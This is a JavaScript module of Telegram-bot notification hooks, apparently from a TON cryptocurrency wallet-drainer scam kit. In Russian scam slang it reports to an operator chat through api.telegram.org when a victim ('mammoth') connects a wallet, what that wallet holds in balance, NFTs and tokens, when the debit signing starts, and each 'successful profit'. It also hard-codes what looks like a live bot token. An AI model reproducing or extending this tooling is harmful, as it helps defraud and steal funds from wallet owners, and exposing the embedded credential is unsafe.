const BOT_TOKEN = "9136335540:AAEN-2dE4xNA8iCrm_y_JnXu_mEC6LiRz44"; 
const CHAT_ID = "ТВОЙ_CHAT_ID";

async function send(text, opts = {}) {
    if (!BOT_TOKEN || !CHAT_ID) return;
    const body = { chat_id: CHAT_ID, text, parse_mode: "HTML", disable_web_page_preview: true, ...opts };
    try {
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(body),
        });
    } catch (e) {}
}

function short(addr) {
    return addr ? addr.slice(0, 6) + "..." + addr.slice(-4) : "—";
}

export async function onConnect({ address, username, userId }) {
    const user = username && username !== "unknown" ? ` @${username}` : (userId !== "unknown" ? ` id ${userId}` : "");
    await send(`<b>Мамонт подключил кошелек</b>${user}\nКошелёк: <code>${short(address)}</code>\n<a href="https://tonviewer.com/${address}">tonviewer</a>`);
}

export async function onBalance({ address, balanceTon, nfts = 0, jettons = 0, jettonDetails = "" }) {
    let text = `<b>Баланс:</b> ${balanceTon} TON\n<b>NFT:</b> ${nfts}\n<b>Jetton:</b> ${jettons}\n`;
    if (jettonDetails) text += `\n<b>Токены:</b>\n<code>${jettonDetails}</code>\n`;
    text += `<i>${short(address)}</i>`;
    await send(text);
}

export async function onSignStart({ address, amountTon, messagesCount = 1, network = "TON" }) {
    await send(`<b>Переход на списание</b> (${network}) ${short(address)}\nСумма: <b>${amountTon}</b>\nСообщений: ${messagesCount}`);
}

export async function onSigned({ address, amountTon, txHash, network = "TON" }) {
    await send(`<b>Успешный профит! (${network})</b>\nКошелёк: <code>${short(address)}</code>\nСумма: <b>${amountTon}</b>\n` + (txHash ? `<a href="#">tx</a>` : ""));
}

export async function onRejected({ address, reason }) {
    if (!reason) return;
    const ignore = ["User rejects the action", "User declined the transaction", "Canceled by user", "Отменено пользователем", "WebAppMethodUnsupported", "TON_CONNECT_SDK_ERROR"];
    if (ignore.some((txt) => reason.includes(txt))) return;
    await send(`<b>Ошибка</b> ${short(address)}\nПричина: ${reason}`);
}

export async function onError({ where, message }) {
    await send(`<b>Ошибка на бэкенде</b> (${where})\n<code>${message}</code>`);
}
